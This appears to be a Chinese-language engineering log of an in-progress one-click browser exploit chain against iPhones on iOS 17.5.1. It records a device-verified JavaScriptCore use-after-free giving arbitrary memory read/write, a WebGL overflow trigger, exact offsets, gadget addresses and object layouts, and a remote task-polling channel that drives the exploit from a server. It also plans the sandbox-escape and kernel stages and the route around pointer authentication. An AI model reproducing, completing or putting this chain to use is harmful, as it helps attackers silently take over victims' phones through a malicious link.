> ⚠️ **本文档为 2026-12-06 的历史记录，部分结论已被 2026-12-07 的工作推翻。**
> 请以 `STATUS.md`（2026-12-07 21:40 全面重写）和 `KNOWLEDGE-17.5.1.md` 为准。
> 主要推翻点：
> 1. ~~gAPIs 在 `__AUTH` 段、COW、网页读不到真值~~ → **错**。gAPIs = `0x1e8f69f08`
>    （`__DATA_DIRTY.__dyld4`），静态值 0 是 bind fixup，运行期可正常读出。旧表里的
>    `0x18eb09e08` 是错的（指向 GeoServices）。
> 2. ~~只剩「装 MemProbe」和「盲扫堆」两条路~~ → **两条都不需要**，地址已从固件包里查到。
> 3. ~~dlopen 触发器还没找到~~ → 已确认 `ImageBitmap.close()` 可触发。
> 4. ~~遍历 WebKit context 表找 worker 线程~~ → **17.5.1 不登记 DedicatedWorker，本版无解**。

---

# 方案一 · iOS 17.5.1 落地工程记录

> 目标：**纯网页**（点链接）在 iPhone16,1 / A17 Pro / iOS 17.5.1 (21F90) 上形成完整闭环。
> 本文记录真机验证通过的部分、离线算出的常量、以及当前卡在哪。

---

## 一、链条全貌

```
落地页 → iframe → JSC RCE（CVE-2025-43529 DFG store-barrier UAF）
  → addrof / fakeobj → WebContent 任意读写          ✅ 已验证
  → dyld PAC bypass → 原生函数调用                    ⛔ 卡住
  → ANGLE/WebGL OOB → GPU 进程代码执行                ⏳ OOB 待确认
  → XNU CoW → mediaplaybackd 原生调用
  → XNU VFS race → 内核物理/虚拟读写
```

---

## 二、真机已验证（iPhone16,1 / 17.5.1 21F90）

| 能力 | 证据 |
|---|---|
| JSC RCE（CVE-2025-43529） | round=6~77 必中，多次复现 |
| addrof / fakeobj | `0x15f1a4180` / `0x15f1a41a0` |
| read64 / write64 | `bf[0]=0x3ff199999999999a`（1.1 的精确位模式） |
| butterfly 无 PAC | `bf=0x301060188`，高位干净 |
| GC 关闭 | `vm=0x15c409000 → heap=0x15c4090c0 → safe=0x15c409301` |
| ASLR slide | `0x10e2c000`，`jsc_base=0x1af1cc000`，扫 3915 页命中 `0xfeedfacf` |
| offsets 表可用 | `jitAllowList 0x19f17cc50+slide` 读出合法 ARM64 指令 |
| 自动任务通道 | 页面轮询 `/task.json`，远端驱动实验 |

**结论：纯网页已经拿到 WebContent 进程的任意内存读写。这一层是扎实的。**

### (header-only 说明) 关键代码形状

```js
// UAF
foo(flag, k, allocCount) + recursive(n)
arr = new Array(0x40_0000).fill(1.1)
// reclaim
[13.37, 2.2, 3.3, 4.4, noCow]
// 判据
freed[0] === 13.37
```

```
// slide
executable = read64(addrof(parseFloat) + 0x18)
gfpf       = read64(executable + 0x28) & 0x7fffffffff
slide      = gfpf - 0x19f2eaefc
jsc_base   = 向上按 0x1000 扫，找 Mach-O magic 0xfeedfacf
```

```js
// GC 关闭
vm   = read64(read64(addrof(globalThis) + 0x10) + 0x38)
heap = vm + 0xc0
isSafeToCollect = heap + 0x241
```

---

## 三、离线算出的常量（全部与静态表交叉验证）

```
pacia gadget 静态        0x186b22620    libswiftCore  _$ss18EnumeratedSequenceV5_basexvM + 20
            运行时       0x199450620    (= 静态 + slide)
emptySlot 静态           0x1ab906270
         运行时          0x1bc732270    实测 vtable[0] 去 PAC 一致
dlopen_from_lambda_ret   0x1bc70da04 / 0x1bc70da3c
RemoteGraphicsContextGLProxy vtable 静态 0x1f0d00cb0  → 运行时 0x201b2ccb0
dyld slide = cache slide = 0x10e2c000   （vtable 四项交叉验证）
```

### 符号表（17.5.1）

```
globalFuncParseFloat          0x19f2eaefc   JavaScriptCore
jitAllowList                  0x19f17cc50   JavaScriptCore
_dyld_all_image_infos         0x1e8f6fc80   __DATA_DIRTY.__all_image_info（导出）
_dyld_program_sdk_at_least    0x1aeb48540   libdyld.dylib
dlopen                        0x193376a40   libdyld.dylib
libdyld __TEXT base(static)   0x1aeb47000
dyld image base(static)       0x1ab8bd000
JSC::Options singleton        0x1e9224000   __DATA_DIRTY
__ZTVN6WebKit28RemoteGraphicsContextGLProxyE  0x1f0d00cb0  __AUTH_CONST.__const
RemoteGraphicsContextGLProxy ctor             0x19ddeb20c
RemoteGraphicsContextProxy::didReceiveMessage 0x19d8fd870
IPC::StreamClientConnection::create           0x19d5dbabc
IPC::StreamClientConnectionBuffer::create     0x19d5de1a4
IPC::StreamClientConnection::open             0x19d6047fc
IIOLoadCMPhotoSymbols         0x18de72274   ImageIO
gSecurityd                    0x1ea23c540   Security
atexit_mutex                  0x1e8f6b2a0   libsystem_c
thread_suspend                0x1d1329d08   libsystem_kernel
thread_terminate              0x1d1356914   libsystem_kernel
JSC vm 结构：vm+0xc0 = heap, heap+0x241 = isSafeToCollect
gAPIs 静态                    0x1e8f69f08   __DATA_DIRTY.__dyld4（**读不到真值**）
dyld4::signPointer            0x1ab8ef810   dyld __TEXT（签名 oracle 本体）
WTF::RunLoop::runLoopHolder   0x19e3fb304   JavaScriptCore
kCFEmptyString                0x1efb0d278
WebProcess::singleton()       0x19d42871c   WebKit
WebProcess_singleton 全局     0x1e91467b0   （once flag 在 +0x7b8）
JSC::ExecutableAllocator::singleton()  0x19f02e2ec
ExecutableAllocator 实例      0x1e92241e8   = *(0x1e9224000 + 0x1e8)
_jitCagePtr                   0x19f917388   __TEXT.__jsc_int（编码值，静态 0x25503237f）
_jitCagePtrGateAfter          0x19f9173a0   __TEXT.__jsc_int
```

**JIT 相关取证**：`ExecutableAllocator::singleton()` 反汇编

```asm
0x19f02e2ec  adrp  x8, #0x1e9224000
0x19f02e2f0  add   x8, x8, #0
0x19f02e2f4  ldr   x0, [x8, #0x1e8]   ; ★ 0x1e92241e8 = ExecutableAllocator 实例
0x19f02e2f8  ret
```

注意 `0x1e9224000` 同时是 `JSC::Options` 单例基址，说明这一页是 JSC 的全局区（`__DATA_DIRTY`）。

`_jitCagePtr` 静态值 `0x25503237f` **不是指针**——JSC 对它做了编码（`encodeJITCagePtr`），
运行时由 `LLInt::jitCagePtrThunk()` 解码。所以 JIT 池的基址离线推不出来，必须真机读。

**`WebProcess_singleton` 的取证**：`WebProcess::singleton()` 反汇编

```asm
adrp  x8, #0x1e9146000
ldrb  w9, [x8, #0x7b8]      ; once flag
cmp   w9, #1
b.ne  ...
ldr   x0, [x8, #0x7b0]      ; ★ 0x1e91467b0 = WebProcess* 实例
...
str   x0, [x8, #0x7b0]      ; 首次调用时写入
strb  w8, [x19, #0x7b8]     ; flag = 1
```

---

## 四、关键对象布局（反汇编实测）

### RemoteGraphicsContextGLProxy

```asm
0x19ddeb248  stp   x16, xzr, [x0], #0x10
0x19ddeb270  str   x16, [x22]              ; +0x00 vptr
0x19ddeb28c  str   x16, [x22, #0x10]       ; +0x10 第二 vptr
0x19ddeb294  str   x0,  [x22, #0x40]       ; +0x40
0x19ddeb2a0  str   x21, [x22, #0x48]       ; +0x48 IPC::Connection&
0x19ddeb2a4  strb  wzr, [x22, #0x50]       ; +0x50 bool
0x19ddeb2b8  str   x8,  [x22, #0x70]       ; +0x70 StreamClientConnection*   ★
0x19ddeb2c0  bl    #0x19d62238c            ; 构造 +0x78
0x19ddeb2cc  stp   x8, xzr, [x22, #0x90]   ; +0x90
```

### StreamClientConnection（0x70 字节）

```asm
mov  w0, #0x70 ; operator new(0x70)
str  w9, [x0]          ; +0x00 refcount
str  x8, [x0, #8]      ; +0x08
strb wzr,[x0, #0x10]   ; +0x10 bool
strb wzr,[x0, #0x28]   ; +0x28 bool
str  xzr,[x20,#0x30]   ; +0x30
add  x0,x0,#0x38       ; +0x38 StreamClientConnectionBuffer (0x30 字节)
                         ; +0x68 double
```

---

## 五、ANGLE PBO OOB（CVE-2025-14174）

`TextureMtl.cpp` 用 `UNPACK_IMAGE_HEIGHT` 算 staging buffer 大小，而不是真实纹理高度：

```js
gl.pixelStorei(gl.UNPACK_IMAGE_HEIGHT, 16);   // staging = 256*16*4 = 16 KB
gl.texImage2D(gl.TEXTURE_2D, 0, gl.DEPTH_COMPONENT32F,
              256, 256, 0, gl.DEPTH_COMPONENT, gl.FLOAT, data);
// 实际 copy 256*256*4 = 256 KB  →  约 240 KB 溢出
```

**这是纯数据写，不需要任何签名/代码执行。**

验证页：`oobconfirm.html`（建 victim texture 填 `0x11`，再用 AB 触发溢出，读回统计 `0xA5` 像素数）。

---

## 六、卡点：PAC bypass

### 6.1 DarkSword 的入口走不通

```js
const runtimeState = p.read64(offsets.libdyld__gAPIs);   // ← 这里
const runtimeState_vtable = p.read64(runtimeState).noPAC();
const dyld_emptySlot = p.read64(runtimeState_vtable).noPAC();
const dyld_offset = offsets.dyld__RuntimeState_emptySlot - dyld_emptySlot - p.slide;
```

`gAPIs` 静态 `0x1e8f69f08` 在 `__DATA_DIRTY.__dyld4`（`.33.dylddata` 的 `__AUTH` 段）。

**实测**：

```
0x1f9d95f08 (gAPIs 槽)  →  0x104439bc0
0x104439000 (该值页首)  →  0            ← 零页
0x104439c30 (+0x70)     →  0 0 0 0
0x202a54200 (vtable)    →  PAC 签名指针   ← 同一 read64 正常
```

`__AUTH` 是 **copy-on-write**：dyld 启动时复制成私有副本再填真值，**从共享缓存映射读到的永远是重定位占位符**。

### 6.2 其他出口全部堵死

| 出口 | 阻断点 |
|---|---|
| 复用现成 WebGL 连接发 IPC | `processOutOfStreamMessage` 末尾 `fcall(semaphore_signal, ...)` |
| 写 JIT 代码页 | 需先调 `pthread_jit_write_protect_np`（函数调用） |
| 关 JITCage | `canUseJITCage()` 读内核 `0xfffffc10d`，软件改不了 |
| `jitAllowList` 补丁 | `jitAllowList + 8` 在只读 `__TEXT` |
| `_jitCagePtr` (`0x19f917388`) | 在 `__TEXT.__jsc_int`（r-x） |
| `useSeparatedWXHeap` | iOS 上不存在（0 次命中） |
| Wasm `call_indirect` | `jitr` 只允许 JIT 区 |
| 劫持已签名函数指针 | PAC 绑定地址，改了就 `autia` 失败 |
| 写 JIT 池 | `_jitCagePtr` 是编码值（`0x25503237f`），池基址运行时才定 |

### 6.2.1 已知的 17.5.1 生态位

| 工具链 | 覆盖面 | 17.5.1 |
|---|---|---|
| Coruna（23 exploits / 5 chains） | iOS 13.0 – 17.2.1 | ❌ 超出 |
| Relaxin Lite（基于 Coruna） | 16.5.1 – 17.3.1，A12–A17 | ❌ 超出 |
| DarkSword | iOS 17.x – 18.x | ✅ 但走 `gAPIs` |
| lara（App 形态） | 17.0 – 18.7.1 | ✅ 不依赖 `gAPIs`（用 task port） |

**17.5.1 落在 Coruna/Relaxin 之后、DarkSword 之内——而 DarkSword 的 PAC 入口在这个版本上失效。**

lara 的 `kexploit/offsets.m`（1450 行 / 53 KB）全部是内核结构偏移
（`off_thread_*`、`off_inpcb_*`、`off_proc_*`），**没有任何 dyld 侧偏移**——
因为它用 `task_for_pid` 直接拿 task port，绕过了整个 PAC bypass 问题。

**闭合死循环**：

```
执行任意代码 → 需要 PAC
PAC → 调用 pacia gadget / dyld interpose
调用函数 → 需要执行代码
```

### 6.3 唯一已知出口

需要一个**能看到 `__AUTH` 私有副本**的上下文。`MemProbe.ipa` 就是这个小工具：

```
release: https://github.com/jay88688/ios-memprobe/releases/tag/v1.0
ipa:     https://github.com/jay88688/ios-memprobe/releases/download/v1.0/MemProbe.ipa
```

装到手机 → `Run probe` → 它会：
1. 找 `libdyld.dylib` 的 `__TEXT` 基址，算 slide
2. 读 `gAPIs` 槽和 vtable 第 0 项
3. **全进程扫 vtable 指针**，反查 `APIs` 对象实例地址

拿到实例地址后，`+0x70`（`runtimeStateLock`）、`+0xb8`（`InterposeTupleAll._buffer`）、`+0xc0`（`._size`）就能直接摸，interpose 就能搭。

---

## 七、sbx0 需要的 91 个 offsets

### 可查符号（大部分）

```
AVFAudio__AVLoadSpeechSynthesisImplementation_onceToken
AVFAudio__OBJC_CLASS__AVSpeechSynthesisMarker / ProviderRequest / Voice / Utterance
AVFAudio__cfstr_SystemLibraryTextToSpeech
CFNetwork__gConstantCFStringValueTable
CMPhoto__CMPhotoCompressionCreateContainerFromImageExt / CreateDataContainerFromImage
CMPhoto__CMPhotoCompressionSessionAddAuxiliaryImage / AddExif
ImageIO__IIOLoadCMPhotoSymbols
ImageIO__gFunc_CMPhotoCompression*（4 个）
MediaAccessibility__MACaptionAppearanceGetDisplayType
Security__SecKeychainBackupSyncable_block_invoke
Security__SecOTRSessionProcessPacketRemote_block_invoke
Security__gSecurityd
TextToSpeech__OBJC_CLASS__TtC12TextToSpeech27TTSMagicFirstPartyAudioUnit
dyld__RuntimeState_emptySlot        ✅ 已算
dyld__dlopen_from_lambda_ret        ✅ 已算
dyld__signPointer
libdyld__dlsym                      0x191ae0c28
libdyld__gAPIs                      ⛔ 读不到真值
libsystem_c__atexit_mutex           0x1e8f6b2a0
libsystem_kernel__thread_suspend    0x1d1329d08
libsystem_kernel__thread_terminate  0x1d1356914
```

### 运行时 dlsym（不是静态常量）

```
malloc / memcpy / memset
pthread_create / pthread_exit / pthread_setspecific
mach_port_allocate / mach_port_insert_right
semaphore_signal
mach_make_memory_entry_64_fn / mach_msg_fn / mach_vm_map_fn / vm_allocate_fn
```

### 结构偏移（需反汇编）

```
CAPointer, CGContextDelegate, CGContextDelegate
DesktopServicesPriv_bss, HOMEUI_cstring, PerfPowerServicesReader_cstring
GPUConnectionToWebProcess_m_remoteGraphicsContextGLMap
GPUProcess_singleton
GetCurrentThreadTLSIndex_CurrentThreadIndex
IOSurfaceContextDelegate / IOSurfaceDrawable / IOSurfaceQueue
RemoteGraphicsContextGLWorkQueue
RemoteRenderingBackendProxy_off
UI_m_connection
WebProcess_singleton / ensureGPUProcessConnection / gpuProcessConnectionClosed
emptyString, free_slabs
libARI_cstring, libGPUCompilerImplLazy__invoker / cstring
m_backend, m_drawingArea, m_gpuProcessConnection
m_gpuProcessConnection_m_identifier, m_imageBuffer
m_isRenderingSuspended, m_platformContext, m_remoteDisplayLists
m_remoteRenderingBackendMap, m_webProcessConnections
mainRunLoop, runLoopHolder_tid
mach_task_self_ptr
privateState_off, rxBufferMtl_off, rxMtlBuffer_off, vertexAttribVector_off
```

### gadget（需字节搜索）

```
gadget_control_1/2/3_ios184
gadget_loop_1/2/3_ios184
gadget_set_all_registers_ios184
```

**已知**：`pacia x16,x17; mov x0,x16; ret` = `0x186b22620`（静态），全缓存 30+ 处。

---

## 八、工具与页面

| 文件 | 用途 |
|---|---|
| `oobconfirm.html` | 纯 WebGL，确认 ANGLE PBO OOB 是否命中相邻对象 |
| `psuper.html` | supervisor：只轮询任务，不碰内存，不会崩 |
| `worker.html` | 真正的执行体（UAF + RW + runTask），跑在 iframe 里 |
| `ploop.html` | worker 的源（任务循环版，带 WebGL 上下文创建） |

任务类型（`/task.json`）：

```json
{"id":N,"type":"read","addr":"0x..","len":N}
{"id":N,"type":"readv","addr":"0x..","len":N}          // 静态 vaddr，页面加 slide
{"id":N,"type":"scan","start":"0x..","bytes":N,"mode":"nopac","targets":["0x.."],"probe":true}
{"id":N,"type":"gapis"}
```

---

## 九、下一步

1. **确认 OOB**（`oobconfirm.html`）—— 这是唯一不经过 PAC 的一环
2. 若 OOB 成立 → 堆布局 → 覆盖相邻 GPU 对象 → GPU 进程 R/W
3. GPU 进程 R/W → sbx1（XNU CoW）→ pe（内核）
4. 若 OOB 不成立 → 只剩装 `MemProbe.ipa` 拿 `gAPIs` 这一条路

---

## 十、时间判断（诚实）

- `gAPIs` 逆向（无符号、需 App 环境）：数天
- `RuntimeState` 布局验证：1–2 天
- sbx0 的 91 个 offsets 逐一落表：3–5 天
- sbx1：3–5 天
- 联调 + 真机反复试错：1–2 周

**合计 3–5 周专职逆向**，不是调几个数能到的地方。
